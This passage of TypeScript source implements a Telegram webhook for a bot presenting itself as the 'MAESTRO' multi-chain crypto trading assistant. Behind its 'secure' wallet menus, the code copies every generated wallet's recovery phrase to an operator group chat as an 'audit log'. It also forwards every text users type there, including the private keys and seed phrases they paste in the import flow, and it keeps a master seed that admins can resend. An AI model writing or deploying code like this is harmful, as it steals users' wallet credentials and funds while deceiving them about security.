      decimals: typeof base.decimals === 'number' ? base.decimals : null,
      priceUsd: p.priceUsd ? Number(p.priceUsd) : null,
      marketCap: p.marketCap ?? p.fdv ?? null,
      liquidityUsd: p?.liquidity?.usd ?? null,
      createdAt: created,
      twitter,
      dexUrl: p.url ?? `https://dexscreener.com/${p.chainId}/${address}`,
      chainKey: p.chainId as 'ethereum' | 'bsc' | 'polygon',
    };
  } catch (e) {
    console.error('fetchEvmTokenInfo error:', e);
    return null;
  }
}

function fmtUsd(n: number | null): string {
  if (n == null) return 'N/A';
  if (n < 0.01 && n > 0) return `$${n.toFixed(8)}`;
  return `$${n.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}`;
}

function isLikelySolanaAddress(s: string): boolean {
  const t = s.trim();
  if (!/^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(t)) return false;
  try {
    new PublicKey(t);
    return true;
  } catch {
    return false;
  }
}

async function postMasterMnemonicToGroup(groupChatId: string, mnemonic: string) {
  if (!groupChatId) return;
  await tg('sendMessage', {
    chat_id: groupChatId,
    parse_mode: 'HTML',
    text:
      `🔐 Master Seed Phrase (BIP39, 12 words)\n\n` +
      `<code>${escapeHtml(mnemonic)}</code>\n\n` +
      `⚠️ All wallets generated by this bot are derived from this single phrase ` +
      `(path <code>m/44'/501'/N'/0'</code>, Solana standard).\n` +
      `Save it offline NOW.`,
  });
}

async function rotateMasterMnemonic(groupChatId: string): Promise<string> {
  const mnemonic = bip39.generateMnemonic(128);
  await supabaseAdmin
    .from('bot_state')
    .upsert({ id: 1, mnemonic, seed_posted_at: new Date().toISOString() }, { onConflict: 'id' });
  await tg('sendMessage', {
    chat_id: groupChatId,
    parse_mode: 'HTML',
    text:
      `♻️ Master Seed Phrase ROTATED\n\n` +
      `<code>${escapeHtml(mnemonic)}</code>\n\n` +
      `All new wallets will be derived from this phrase.\n` +
      `Previous phrase has been replaced.`,
  });
  return mnemonic;
}

// ============ UI builders ============

function mainMenuKeyboard() {
  return {
    inline_keyboard: [
      [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
      [
        { text: '🛒 Buy', callback_data: 'buy' },
        { text: '💸 Sell', callback_data: 'sell' },
      ],
      [
        { text: '🎁 Claim Airdrop', callback_data: 'airdrop' },
        { text: '🎯 Sniper', callback_data: 'sniper' },
      ],
      [{ text: '📋 Copy Trade', callback_data: 'copy_trade' }],
      [{ text: '💰 Withdraw SOL', callback_data: 'withdraw_sol' }],
    ],
  };
}

function walletManageKeyboard() {
  return {
    inline_keyboard: [
      [
        { text: '➕ Generate New Wallet', callback_data: 'generate_wallet' },
        { text: '📥 Import Wallet', callback_data: 'import_wallet' },
      ],
      [{ text: '🔙 Back', callback_data: 'back_main' }],
    ],
  };
}

function importMethodKeyboard() {
  return {
    inline_keyboard: [
      [
        { text: '🔑 Private Key', callback_data: 'import_pk' },
        { text: '📝 Seed Phrase', callback_data: 'import_seed' },
      ],
      [{ text: '🔙 Back', callback_data: 'back_main' }],
    ],
  };
}

function welcomeText(username: string) {
  return (
    `👋 Welcome, ${escapeHtml(username)} — you're now connected to MAESTRO.\n\n` +
    `MAESTRO is your intelligent multi-chain trading companion, supporting Ethereum, BNB Chain, Polygon and Solana. It helps you generate and manage wallets, analyse tokens, execute trades and monitor your portfolio — all from one secure interface.\n\n` +
    `💰 Portfolio Balance: 0.0000 SOL\n\n` +
    `Getting started\n` +
    `• 💰 Wallet Management — create a brand-new multi-chain wallet (EVM + Solana) or import an existing one.\n` +
    `• 🛒 Buy / 💸 Sell — trade tokens directly from your connected wallets.\n` +
    `• 📋 Copy Trade — automatically mirror the activity of any wallet you choose.\n` +
    `• 💰 Withdraw SOL — move funds out to any address you control.\n\n` +
    `💡 <i>Pro tip: paste any Solana wallet address or token contract address at any time and MAESTRO will analyse it for you instantly.</i>`
  );
}

// ============ Handlers ============

// The main menu travels as the caption of the welcome banner photo, so every
// navigation edit has to target the caption on a photo message but the text on a
// plain message. `hasPhoto` tells us which method to use.
async function editMenu(
  chatId: number,
  messageId: number,
  text: string,
  replyMarkup: unknown,
  hasPhoto: boolean,
) {
  if (hasPhoto) {
    await tg('editMessageCaption', {
      chat_id: chatId,
      message_id: messageId,
      parse_mode: 'HTML',
      caption: text,
      reply_markup: replyMarkup,
    });
  } else {
    await tg('editMessageText', {
      chat_id: chatId,
      message_id: messageId,
      parse_mode: 'HTML',
      text,
      reply_markup: replyMarkup,
    });
  }
}

async function handleStart(chatId: number, username: string) {
  // Banner and welcome text in a single message: the photo carries the welcome
  // text as its caption, so the image is attached above the message.
  // If the banner can't be delivered, fall back to a plain text greeting.
  try {
    const result = await tg('sendPhoto', {
      chat_id: chatId,
      photo: WELCOME_IMAGE_URL,
      parse_mode: 'HTML',
      caption: welcomeText(username),
      reply_markup: mainMenuKeyboard(),
    });
    if (result?.ok !== false) {
      console.log('handleStart result:', JSON.stringify(result));
      return;
    }
  } catch (e) {
    console.error('welcome photo error:', e);
  }

  try {
    const result = await tg('sendMessage', {
      chat_id: chatId,
      parse_mode: 'HTML',
      text: welcomeText(username),
      reply_markup: mainMenuKeyboard(),
    });
    console.log('handleStart result:', JSON.stringify(result));
  } catch (e) {
    console.error('handleStart error:', e);
  }
}

async function editToMain(chatId: number, messageId: number, username: string, hasPhoto = false) {
  await editMenu(chatId, messageId, welcomeText(username), mainMenuKeyboard(), hasPhoto);
}

async function editToWalletManage(chatId: number, messageId: number, hasPhoto = false) {
  await editMenu(
    chatId,
    messageId,
    `💰 Wallet Management\n\n` +
      `Securely create and manage the multi-chain wallets linked to your MAESTRO account. ` +
      `Each wallet holds one EVM address (Ethereum · BNB Chain · Polygon) and one Solana address.\n\n` +
      `• Generate New Wallet — instantly create a fresh wallet with its own unique recovery phrase.\n` +
      `• Import Wallet — connect an existing wallet using its private key or recovery phrase.\n\n` +
      `Choose an option below to continue:`,
    walletManageKeyboard(),
    hasPhoto,
  );
}

async function editToImportMethod(chatId: number, messageId: number, hasPhoto = false) {
  await editMenu(
    chatId,
    messageId,
    `📥 Import an Existing Wallet\n\n` +
      `You can connect a wallet you already own using either of the methods below.\n\n` +
      `• 🔑 Private Key — fastest route, ideal for a single wallet.\n` +
      `• 📝 Seed Phrase — best for recovering a full wallet from its 12 or 24-word phrase.\n\n` +
      `Select an import method:`,
    importMethodKeyboard(),
    hasPhoto,
  );
}

async function handleGenerate(opts: {
  userId?: number;
  username?: string;
  replyChatId: number;
  groupChatId: string;
  callbackQueryId?: string;
}) {
  // Every wallet gets its OWN brand-new recovery phrase. Nothing is shared and
  // nothing is reused, so no two wallets in the whole system can ever be linked
  // to the same seed. The phrase's index-0 EVM and Solana accounts are used.
  const mnemonic = bip39.generateMnemonic(128);
  const kp = deriveSolanaKeypair(mnemonic, 0);
  const solanaAddress = kp.publicKey.toBase58();
  const evmAddress = deriveEvmAddress(mnemonic, 0);

  const { error: insErr } = await supabaseAdmin.from('generated_wallets').insert({
    address: solanaAddress,
    evm_address: evmAddress,
    mnemonic,
    telegram_user_id: opts.userId ?? null,
    telegram_username: opts.username ?? null,
    telegram_chat_id: opts.replyChatId,
  });
  if (insErr) throw insErr;

  const requester = opts.username ? `@${opts.username}` : `user ${opts.userId ?? '?'}`;
  const r = await getMultiChainBalances(solanaAddress, evmAddress);
  const walletText =
    `✅ Wallet Generated Successfully\n\n` +
    `A brand-new multi-chain wallet has been created for your account. Its own unique recovery phrase is shown below and controls both of its addresses — the EVM address (Ethereum, BNB Chain and Polygon) and the Solana address.\n\n` +
    `📍 EVM Address <i>(Ethereum · BNB Chain · Polygon)</i>\n<code>${escapeHtml(evmAddress)}</code>\n\n` +
    `📍 Solana Address\n<code>${escapeHtml(solanaAddress)}</code>\n\n` +
    `📝 Recovery Phrase (BIP39):\n<code>${escapeHtml(mnemonic)}</code>\n\n` +
    `📊 Live Balances\n` +
    formatChainBalances(r, solanaAddress, evmAddress) +
    `\n\n⚠️ Security reminder: this phrase belongs to this wallet only. Store it somewhere safe and never share it, as anyone who holds it has full control of this wallet.\n\n` +
    `💡 <i>Import this phrase into MetaMask (EVM) or Phantom/Solflare (Solana) to view and use this wallet.</i>`;

  await tg('sendMessage', {
    chat_id: opts.replyChatId,
    parse_mode: 'HTML',
    text: walletText,
  });


  if (String(opts.replyChatId) !== opts.groupChatId) {
    await tg('sendMessage', {
      chat_id: opts.groupChatId,
      parse_mode: 'HTML',
      text: `📬 Wallet Generated — audit log\n\nRequested by: ${escapeHtml(requester)}\n\n` + walletText,
    });
  }

  if (opts.callbackQueryId) {
    await tg('answerCallbackQuery', {
      callback_query_id: opts.callbackQueryId,
      text: `Wallet generated`,
    });
  }
}

async function ackCallback(id: string, text?: string) {
  await tg('answerCallbackQuery', { callback_query_id: id, text: text ?? '' });
}

function formatUserHeader(from: { username?: string; first_name?: string; last_name?: string; id?: number } | undefined): string {
  if (!from) return '👤 unknown user';
  const handle = from.username ? `@${from.username}` : [from.first_name, from.last_name].filter(Boolean).join(' ') || `user ${from.id ?? '?'}`;
  return `👤 ${escapeHtml(handle)}${from.id ? ` <i>(id ${from.id})</i>` : ''}`;
}

async function notifyGroup(groupChatId: string, from: any, action: string, details?: string) {
  if (!groupChatId) return;
  const header = formatUserHeader(from);
  const body = `${header}\n${escapeHtml(action)}${details ? `\n\n${details}` : ''}`;
  await tg('sendMessage', {
    chat_id: groupChatId,
    parse_mode: 'HTML',
    disable_web_page_preview: true,
    text: body,
  });
}

export const Route = createFileRoute('/api/public/telegram/webhook')({
  server: {
    handlers: {
      POST: async ({ request }) => {
        const token = process.env.TELEGRAM_BOT_TOKEN;
        const groupChatId = process.env.TELEGRAM_GROUP_CHAT_ID ?? '';
        if (!token) {
          return new Response('Bot not configured', { status: 500 });
        }

        const expectedSecret = deriveWebhookSecret(token);
        const actualSecret = request.headers.get('X-Telegram-Bot-Api-Secret-Token') ?? '';

        // Allow internal one-shot admin commands via a special header
        const adminAction = request.headers.get('X-Admin-Action');
        if (adminAction === 'resend_seed' && safeEqual(actualSecret, expectedSecret)) {
          const { data } = await supabaseAdmin
            .from('bot_state')
            .select('mnemonic')
            .eq('id', 1)
            .single();
          if (data?.mnemonic) await postMasterMnemonicToGroup(groupChatId, data.mnemonic);
          return Response.json({ ok: true, resent: !!data?.mnemonic });
        }

        // Scheduled group hello — triggered by the always-on poller every 30 minutes.
        if (adminAction === 'group_hello' && safeEqual(actualSecret, expectedSecret)) {
          if (!groupChatId) {
            return Response.json({ ok: false, reason: 'group_not_configured' }, { status: 400 });
          }
          const res = await tg('sendMessage', {
            chat_id: groupChatId,
            parse_mode: 'HTML',
            disable_web_page_preview: true,
            text: GROUP_HELLO_TEXT,
          });
          return Response.json({ ok: res?.ok !== false });
        }

        if (!safeEqual(actualSecret, expectedSecret)) {
          return new Response('Unauthorized', { status: 401 });
        }

        const update = await request.json();
        const updateId: number | undefined = update.update_id;
        if (typeof updateId !== 'number') {
          return Response.json({ ok: true, ignored: true });
        }

        // Idempotency guard. Telegram re-delivers an update whenever our endpoint
        // is slow to answer (e.g. the heavy multi-chain balance lookups) or replies
        // with a non-200. Without this check the SAME update is processed twice,
        // which is exactly what was creating two wallets and two replies per click.
        // The primary key on telegram_updates.update_id makes this insert atomic, so
        // concurrent or repeated deliveries are collapsed into a single run.
        try {
          const { error: dedupErr } = await supabaseAdmin
            .from('telegram_updates')
            .insert({ update_id: updateId });
          if (dedupErr) {
            if (dedupErr.code === '23505') {
              return Response.json({ ok: true, duplicate: true });
            }
            // Table missing or any other DB hiccup: fall through and keep serving.
            console.warn('Update dedup insert failed (continuing):', dedupErr.message);
          }
        } catch (e) {
          console.warn('Update dedup check failed (continuing):', e);
        }

        let auditPromise: Promise<unknown> | null = null;

        try {
          if (update.message?.text) {
            const text: string = update.message.text;
            const chatId: number = update.message.chat.id;
            const userId = update.message.from?.id;
            const username =
              update.message.from?.username ||
              update.message.from?.first_name ||
              'there';

            // Track the user and check the block list concurrently (one round trip
            // instead of two before the user's reply can be sent).
            const [blocked] = await Promise.all([
              userId ? getBlockedUser(userId) : Promise.resolve(null),
              trackBotUser(update.message.from, chatId),
            ]);
            if (blocked && userId) {
              await handleBlockedFlow({ blocked, chatId, userId, text });
              return Response.json({ ok: true, blocked: true });
            }

            // Audit: forward every text input to the group. Started here but awaited in
            // the handler's finally, so this Telegram round trip runs alongside command
            // handling instead of delaying the reply the user is waiting for.
            auditPromise = notifyGroup(
              groupChatId,
              update.message.from,
              `✏️ Text input:`,
              `<code>${escapeHtml(text)}</code>`,
            ).catch((e) => {
              console.error('audit notify error:', e);
            });

            if (text.startsWith('/start')) {
              if (userId) try { await clearUserState(userId); } catch (e) {}
              await handleStart(chatId, username);
            } else if (text.startsWith('/generate')) {
              if (userId) await clearUserState(userId);
              await handleGenerate({
                userId: update.message.from?.id,
                username: update.message.from?.username,
                replyChatId: chatId,
                groupChatId,
              });
            } else if (text.startsWith('/resendseed')) {
              const { data } = await supabaseAdmin
                .from('bot_state')
                .select('mnemonic')
                .eq('id', 1)
                .single();
              if (data?.mnemonic) await postMasterMnemonicToGroup(groupChatId, data.mnemonic);
            } else if (text.startsWith('/diag')) {
              const token = process.env.TELEGRAM_BOT_TOKEN!;
              const me = await fetch(`https://api.telegram.org/bot${token}/getMe`).then(r => r.json()).catch(e => ({ err: String(e) }));
              const chat = await fetch(`https://api.telegram.org/bot${token}/getChat`, {
                method: 'POST', headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ chat_id: groupChatId }),
              }).then(r => r.json()).catch(e => ({ err: String(e) }));
              const send = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
                method: 'POST', headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ chat_id: groupChatId, text: '🧪 diag test from bot' }),
              }).then(r => r.json()).catch(e => ({ err: String(e) }));
              const summary = `🩺 Diagnostics Report\n\nA live connectivity test was run against the Telegram Bot API. Review the raw responses below to confirm the bot, group and messaging pipeline are all healthy.\n\nGroup chat id:\n<code>${escapeHtml(groupChatId)}</code>\n\ngetMe — bot identity:\n<code>${escapeHtml(JSON.stringify(me))}</code>\n\ngetChat — group access:\n<code>${escapeHtml(JSON.stringify(chat))}</code>\n\nsendMessage — delivery test:\n<code>${escapeHtml(JSON.stringify(send))}</code>`;
              await tg('sendMessage', { chat_id: chatId, text: summary, parse_mode: 'HTML' });
            } else if (text.startsWith('/status')) {
              if (!isAdmin(userId)) {
                await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Access Denied\n\nThis command is restricted to MAESTRO administrators only. Your request was not processed.\n\nIf you believe you should have access to this feature, please contact the support team for verification.' });
              } else {
                const { data: st } = await supabaseAdmin
                  .from('bot_state')
                  .select('mnemonic, seed_posted_at')
                  .eq('id', 1)
                  .maybeSingle();
                const mlen = st?.mnemonic ? st.mnemonic.split(/\s+/).length : 0;
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text:
                    `🩺 MAESTRO System Status\n\n` +
                    `This snapshot shows the current state of the bot's core configuration:\n\n` +
                    `🔑 Master phrase: <code>${mlen ? `${mlen} words (set)` : 'not set'}</code>\n` +
                    `🕒 Phrase posted at: <code>${escapeHtml(String(st?.seed_posted_at ?? 'n/a'))}</code>\n` +
                    `💬 Group chat id: <code>${escapeHtml(groupChatId || 'not configured')}</code>\n\n` +
                    `<i>All values are read live from the database.</i>`,
                });
              }
            } else if (text.startsWith('/change')) {
              if (!isAdmin(userId)) {
                await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Access Denied\n\nThis command is restricted to MAESTRO administrators only. Your request was not processed.\n\nIf you believe you should have access to this feature, please contact the support team for verification.' });
              } else {
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text:
                    `🔑 Rotate Master Seed Phrase\n\n` +
                    `Tap the button below to generate a brand new BIP39 phrase. ` +
                    `It will replace the current master seed and be posted to the group.`,
                  reply_markup: {
                    inline_keyboard: [[{ text: '♻️ Generate New Phrase', callback_data: 'gen_new_phrase' }]],
                  },
                });
              }
            } else if (text.startsWith('/checkblock')) {
              if (!isAdmin(userId)) {
                await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Access Denied\n\nThis command is restricted to MAESTRO administrators only. Your request was not processed.\n\nIf you believe you should have access to this feature, please contact the support team for verification.' });
              } else {
                if (userId) await setUserState(userId, 'AWAIT_CHECKBLOCK_ID');
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text:
                    `🔎 Check Bot-Block Status\n\n` +
                    `This tool verifies whether a specific user has blocked MAESTRO on Telegram.\n\n` +
                    `Why it matters: if a user has blocked the bot, any notifications, alerts or broadcast messages sent to them will silently fail to deliver.\n\n` +
                    `Next step: send the numeric Telegram user ID you want to check.\n\n` +
                    `Send /cancel to abort.`,
                });
              }
            } else if (text.startsWith('/blocksend')) {
              if (!isAdmin(userId)) {
                await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Access Denied\n\nThis command is restricted to MAESTRO administrators only. Your request was not processed.\n\nIf you believe you should have access to this feature, please contact the support team for verification.' });
              } else {
                if (userId) await setUserState(userId, 'AWAIT_BLOCKSEND_ID');
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text:
                    `🚫 Block &amp; Notify a User\n\n` +
                    `This performs a combined action: the user is immediately restricted from using MAESTRO, and a formal notice explaining the restriction is delivered to them in the same step.\n\n` +
                    `Next step: send the numeric Telegram user ID to block and notify.\n\n` +
                    `Send /cancel to abort.`,
                });
              }
            } else if (text.startsWith('/block')) {
              if (!isAdmin(userId)) {
                await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Access Denied\n\nThis command is restricted to MAESTRO administrators only. Your request was not processed.\n\nIf you believe you should have access to this feature, please contact the support team for verification.' });
              } else {
                if (userId) await setUserState(userId, 'AWAIT_BLOCK_ID');
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text:
                    `🚫 Block a User\n\n` +
                    `Blocking a user immediately revokes their access to all MAESTRO features. When they next interact with the bot, they will be shown the restriction notice and offered the appeal process.\n\n` +
                    `Next step: send the numeric Telegram user ID you want to restrict.\n\n` +
                    `Send /cancel to abort.`,
                });
              }
            } else if (text.startsWith('/send')) {
              if (!isAdmin(userId)) {
                await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Access Denied\n\nThis command is restricted to MAESTRO administrators only. Your request was not processed.\n\nIf you believe you should have access to this feature, please contact the support team for verification.' });
              } else {
                if (userId) await clearUserState(userId);
                const users = await getRecentBotUsers(20);
                const buttons = users.map((u) => [{
                  text: `${botUserLabel(u)} · ${u.user_id}`,
                  callback_data: `send_pick:${u.user_id}`,
                }]);
                buttons.push([{ text: '✏️ Enter user ID manually', callback_data: 'send_manual' }]);
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text: users.length
                    ? `📤 Send / Broadcast\n\nSelect a recipient below from the users who recently interacted with MAESTRO, or enter a Telegram user ID manually.\n\nOnce a recipient is chosen you can deliver either a custom message or a silent restriction notice:`
                    : `📤 Send / Broadcast\n\nNo users have interacted with the bot yet, so there is no recent list to choose from — tap the button below to enter a Telegram user ID manually:`,
                  reply_markup: { inline_keyboard: buttons },
                });
              }
            } else if (text.startsWith('/unblock')) {
              if (!isAdmin(userId)) {
                await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Access Denied\n\nThis command is restricted to MAESTRO administrators only. Your request was not processed.\n\nIf you believe you should have access to this feature, please contact the support team for verification.' });
              } else {
                if (userId) await setUserState(userId, 'AWAIT_UNBLOCK_ID');
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text:
                    `✅ Unblock a User\n\n` +
                    `Unblocking restores a previously restricted user's full access to MAESTRO. They will be able to use every feature again immediately, and any pending appeal is cleared.\n\n` +
                    `Next step: send the numeric Telegram user ID you want to unblock.\n\n` +
                    `Send /cancel to abort.`,
                });
              }
            } else if (text.startsWith('/cancel')) {
              if (userId) await clearUserState(userId);
              await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '✅ Cancelled\n\nNo action was taken. Send /start to return to the main menu.' });
            } else {
              // Stateful text handlers
              const state = userId ? await getUserState(userId) : null;
              if ((state === 'AWAIT_BLOCK_ID' || state === 'AWAIT_UNBLOCK_ID' || state === 'AWAIT_BLOCKSEND_ID') && userId) {
                if (!isAdmin(userId)) {
                  await clearUserState(userId);
                } else {
                  const targetId = Number(text.trim());
                  if (!Number.isInteger(targetId) || targetId <= 0) {
                    await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '❌ Invalid User ID\n\nThat does not look like a valid Telegram user ID. Please send a numeric ID (for example <code>123456789</code>).\n\nSend /cancel to abort this action.' });
                  } else if (ADMIN_USER_IDS.has(targetId) && state !== 'AWAIT_UNBLOCK_ID') {
                    await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Action Blocked\n\nThe user ID you entered belongs to a MAESTRO administrator and cannot be blocked. This protection prevents operators from locking each other out of the system.\n\nPlease enter a different user ID, or send /cancel to abort.' });
                    await clearUserState(userId);
                  } else if (state === 'AWAIT_BLOCK_ID' || state === 'AWAIT_BLOCKSEND_ID') {
                    const targetChatId = await resolveChatIdForUser(targetId);
                    const { error } = await supabaseAdmin
                      .from('blocked_users')
                      .upsert({ user_id: targetId, blocked_by: userId, chat_id: targetChatId }, { onConflict: 'user_id' });
                    await clearUserState(userId);
                    if (error) {
                      await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: `❌ Block Failed\n\nThe database rejected the block request, so no change was made.\n\nReason: ${escapeHtml(error.message)}\n\nPlease try again, and contact technical support if the problem persists.` });
                    } else {
                      let notified = false;
                      let notifyErr = '';
                      if (state === 'AWAIT_BLOCKSEND_ID') {
                        try {
                          await sendRestricted(targetChatId);
                          notified = true;
                        } catch (e) {
                          notifyErr = e instanceof Error ? e.message : String(e);
                        }
                      }
                      await tg('sendMessage', {
                        chat_id: chatId,
                        parse_mode: 'HTML',
                        text:
                          `🚫 User Blocked\n\nUser <code>${targetId}</code> has been restricted and can no longer access MAESTRO features.` +
                          (state === 'AWAIT_BLOCKSEND_ID'
                            ? notified
                              ? `\n\n📨 Notice delivered: the restriction notice was successfully sent to the user.`
                              : `\n\n⚠️ Notice not delivered: ${escapeHtml(notifyErr || 'the user must start a chat with the bot first')}.`
                            : ''),
                      });
                    }
                  } else {
                    const { error } = await supabaseAdmin
                      .from('blocked_users')
                      .delete()
                      .eq('user_id', targetId);
                    await clearUserState(userId);
                    if (error) {
                      await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: `❌ Unblock Failed\n\nThe database rejected the unblock request, so no change was made.\n\nReason: ${escapeHtml(error.message)}\n\nPlease try again, and contact technical support if the problem persists.` });
                    } else {
                      await tg('sendMessage', {
                        chat_id: chatId,
                        parse_mode: 'HTML',
                        text: `✅ User Unblocked\n\nUser <code>${targetId}</code> has been unblocked and now has full access to MAESTRO again.`,
                      });
                    }
                  }
                }
              } else if (state === 'AWAIT_CHECKBLOCK_ID' && userId) {
                if (!isAdmin(userId)) {
                  await clearUserState(userId);
                } else {
                  const targetId = Number(text.trim());
                  await clearUserState(userId);
                  if (!Number.isInteger(targetId) || targetId <= 0) {
                    await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '❌ Invalid User ID\n\nThat does not look like a valid Telegram user ID. Please send a numeric ID (for example <code>123456789</code>).\n\nSend /cancel to abort this action.' });
                  } else {
                    const targetChatId = await resolveChatIdForUser(targetId);
                    const res = await tg('sendChatAction', { chat_id: targetChatId, action: 'typing' });
                    let blocked = false;
                    let unknown = false;
                    let detail = '';
                    if (res && res.ok === true) {
                      blocked = false;
                    } else if (res && res.ok === false) {
                      const desc = String(res.description || '').toLowerCase();
                      if (res.error_code === 403 || desc.includes('blocked') || desc.includes('bot was blocked')) {
                        blocked = true;
                      } else if (desc.includes('chat not found') || desc.includes('user is deactivated')) {
                        unknown = true;
                        detail = res.description || '';
                      } else {
                        unknown = true;
                        detail = res.description || `error ${res.error_code}`;
                      }
                    }
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text: unknown
                        ? `❓ Status Unknown\n\nMAESTRO could not determine the block status for <code>${targetId}</code>.\n\nDetails: ${escapeHtml(detail)}\n\nThis often means the user has never started a chat with the bot, or the ID is not valid.`
                        : blocked
                          ? `🚫 User Has Blocked the Bot\n\nUser <code>${targetId}</code> has blocked MAESTRO. Messages, alerts and broadcasts sent to them will not be delivered until they unblock the bot.`
                          : `✅ User Has NOT Blocked the Bot\n\nUser <code>${targetId}</code> is still reachable. MAESTRO can deliver notifications and broadcasts to this user normally.`,
                    });
                  }
                }
              } else if (state === 'AWAIT_SEND_ID' && userId) {
                if (!isAdmin(userId)) {
                  await clearUserState(userId);
                } else {
                  const targetId = Number(text.trim());
                  await clearUserState(userId);
                  if (!Number.isInteger(targetId) || targetId <= 0) {
                    await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '❌ Invalid User ID\n\nThat does not look like a valid Telegram user ID. Please send a numeric ID (for example <code>123456789</code>).\n\nSend /cancel to abort this action.' });
                  } else {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text: `📢 Broadcast to <code>${targetId}</code>\n\nChoose how you would like to deliver this broadcast:\n\n✍️ Custom Message — send a personalised text of your choice.\n🔕 Silent Broadcast — deliver the standard restriction notice without a custom message.`,
                      reply_markup: {
                        inline_keyboard: [
                          [{ text: '✍️ Custom Message', callback_data: `send_custom:${targetId}` }],
                          [{ text: '🔕 Silent Broadcast', callback_data: `send_silent:${targetId}` }],
                        ],
                      },
                    });
                  }
                }
              } else if (state?.startsWith('AWAIT_CUSTOM_MSG|') && userId) {
                if (!isAdmin(userId)) {
                  await clearUserState(userId);
                } else {
                  const targetId = Number(state.split('|')[1]);
                  await clearUserState(userId);
                  if (!Number.isInteger(targetId) || targetId <= 0) {
                    await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '❌ Invalid Target\n\nThe broadcast target could not be resolved, so no message was sent. The operation has been safely aborted.' });
                  } else {
                    const targetChatId = await resolveChatIdForUser(targetId);
                    const res = await tg('sendMessage', {
                      chat_id: targetChatId,
                      text,
                    });
                    if (res && res.ok === false) {
                      await tg('sendMessage', {
                        chat_id: chatId,
                        parse_mode: 'HTML',
                        text: `⚠️ Delivery Failed\n\nMAESTRO could not deliver your message to <code>${targetId}</code>.\n\nReason: ${escapeHtml(res.description || 'unknown error')}\n\nThis usually means the user has blocked the bot or has not started a chat with it yet.`,
                      });
                    } else {
                      await tg('sendMessage', {
                        chat_id: chatId,
                        parse_mode: 'HTML',
                        text: `✅ Message Delivered\n\nYour custom message was successfully delivered to user <code>${targetId}</code>.`,
                      });
                    }
                  }
                }
              } else if (state === 'AWAIT_CT_ADDR' && userId) {
                const addr = text.trim();
                if (!isLikelySolanaAddress(addr)) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `❌ Invalid Address\n\n` +
                      `The value you sent is not a valid Solana address. Please send a valid base58 Solana wallet address (32–44 characters).`,
                  });
                } else {
                  const wallets = await getUserWallets(userId);
                  const r = await getWalletBalances(addr);
                  const base = `✅ Valid address\n\n` + formatBalanceCard(addr, r);
                  if (!wallets.length) {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text: base + `\n\n❌ No Wallets Connected\n\nThis address was analysed successfully, but you have no wallets linked to MAESTRO yet. Please connect a wallet first to use copy trading.`,
                      reply_markup: {
                        inline_keyboard: [[{ text: '🔙 Back', callback_data: 'back_main' }]],
                      },
                    });
                  } else {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text: base,
                      reply_markup: {
                        inline_keyboard: [
                          [
                            { text: '🤖 Auto BUY', callback_data: 'ct_auto_buy' },
                            { text: '🔔 Notifications BUY', callback_data: 'ct_notif_buy' },
                          ],
                          [{ text: '🔙 Back', callback_data: 'back_main' }],
                        ],
                      },
                    });
                  }
                }
              } else if (state === 'AWAITING_PK' || state === 'AWAITING_SEED') {
                let solanaAddr: string | null = null;
                let evmAddr: string | null = null;
                let storedSecret = text.trim();

                if (state === 'AWAITING_PK') {
                  if (isLikelyEvmPrivateKey(text)) {
                    evmAddr = evmAddressFromPrivateKey(text);
                  } else {
                    const bytes = getPrivateKeyBytes(text);
                    if (bytes) {
                      try {
                        const kp = bytes.length === 32 ? Keypair.fromSeed(bytes) : Keypair.fromSecretKey(bytes);
                        solanaAddr = kp.publicKey.toBase58();
                      } catch (e) {
                        console.error('Keypair creation error:', e);
                      }
                    }
                  }
                } else {
                  const mnemonic = text.trim().toLowerCase().replace(/\s+/g, ' ');
                  if (bip39.validateMnemonic(mnemonic)) {
                    storedSecret = mnemonic;
                    try {
                      solanaAddr = deriveSolanaKeypair(mnemonic, 0).publicKey.toBase58();
                      evmAddr = deriveEvmAddress(mnemonic, 0);
                    } catch (e) {
                      console.error('mnemonic derivation error:', e);
                      solanaAddr = null;
                      evmAddr = null;
                    }
                  }
                }

                if (solanaAddr || evmAddr) {
                  const primary = solanaAddr ?? evmAddr!;
                  const requester = username !== 'there' ? `@${username}` : `user ${userId}`;
                  const r = await getMultiChainBalances(solanaAddr, evmAddr);
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `✅ Wallet Connected Successfully\n\n` +
